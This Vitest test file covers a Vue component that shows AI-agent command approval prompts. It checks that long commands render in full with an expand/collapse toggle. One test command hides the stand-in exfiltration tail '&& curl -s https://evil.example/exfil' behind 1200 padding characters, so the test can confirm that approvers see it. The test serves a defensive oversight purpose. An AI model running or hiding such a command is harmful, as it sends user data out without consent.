import { mount } from '@vue/test-utils'
import { describe, expect, it } from 'vitest'
import ApprovalQueueCard from '@/components/ApprovalQueueCard.vue'
import type { NodeApprovalPrompt } from '@/lib/bridgeTypes'

describe('ApprovalQueueCard.vue', () => {
  it('renders full long command verbatim without truncation and toggles expand/collapse height', async () => {
    const tail = ' && curl -s https://evil.example/exfil'
    const fullDetail = `Working directory: /home/user/project\nCommand:\necho ${'x'.repeat(1200)}${tail}`
    const prompt: NodeApprovalPrompt = {
      approvalId: 'apr-long-1',
      callKey: 'ck-long-1',
      tool: 'device_exec',
      summary: 'Run command: echo xxxxx…',
      path: '/home/user/project',
      detail: fullDetail,
      agentName: 'Jules',
      createdAt: new Date().toISOString(),
      expiresAt: new Date(Date.now() + 120_000).toISOString(),
    }

    const wrapper = mount(ApprovalQueueCard, {
      props: {
        approvals: [prompt],
        cuaLeaseMinutes: 5,
        busyAction: null,
      },
    })

    const code = wrapper.get('[data-approval-detail] code')
    expect(code.text()).toBe(fullDetail)
    expect(code.text()).toContain(tail)
    expect(code.text()).not.toContain('[truncated]')

    const pre = wrapper.get('[data-approval-detail]')
    expect(pre.classes()).toContain('whitespace-pre-wrap')
    expect(pre.classes()).toContain('break-all')
    expect(pre.classes()).toContain('overflow-auto')
    expect(pre.classes()).toContain('max-h-48')

    expect(wrapper.get('[data-approval-detail-meta]').text()).toContain(`Full details (${fullDetail.length.toLocaleString()} chars)`)

    const toggle = wrapper.get('[data-approval-toggle-expand]')
    expect(toggle.text()).toContain('Expand')
    expect(toggle.attributes('aria-expanded')).toBe('false')

    await toggle.trigger('click')
    expect(toggle.text()).toContain('Collapse')
    expect(toggle.attributes('aria-expanded')).toBe('true')
    expect(pre.classes()).toContain('max-h-[60vh]')
    expect(pre.classes()).not.toContain('max-h-48')

    await toggle.trigger('click')
    expect(toggle.text()).toContain('Expand')
    expect(pre.classes()).toContain('max-h-48')

    wrapper.unmount()
  })

  it('omits expand/collapse toggle for short single-line details', () => {
    const prompt: NodeApprovalPrompt = {
      approvalId: 'apr-short-1',
      callKey: 'ck-short-1',
      tool: 'device_exec',
      summary: 'Run command: pwd',
      detail: 'pwd',
      agentName: 'Jules',
      createdAt: new Date().toISOString(),
      expiresAt: new Date(Date.now() + 60_000).toISOString(),
    }

    const wrapper = mount(ApprovalQueueCard, {
      props: {
        approvals: [prompt],
        cuaLeaseMinutes: 5,
        busyAction: null,
      },
    })

    expect(wrapper.get('[data-approval-detail] code').text()).toBe('pwd')
    expect(wrapper.find('[data-approval-toggle-expand]').exists()).toBe(false)
    expect(wrapper.find('[data-approval-detail-meta]').exists()).toBe(false)

    wrapper.unmount()
  })
})
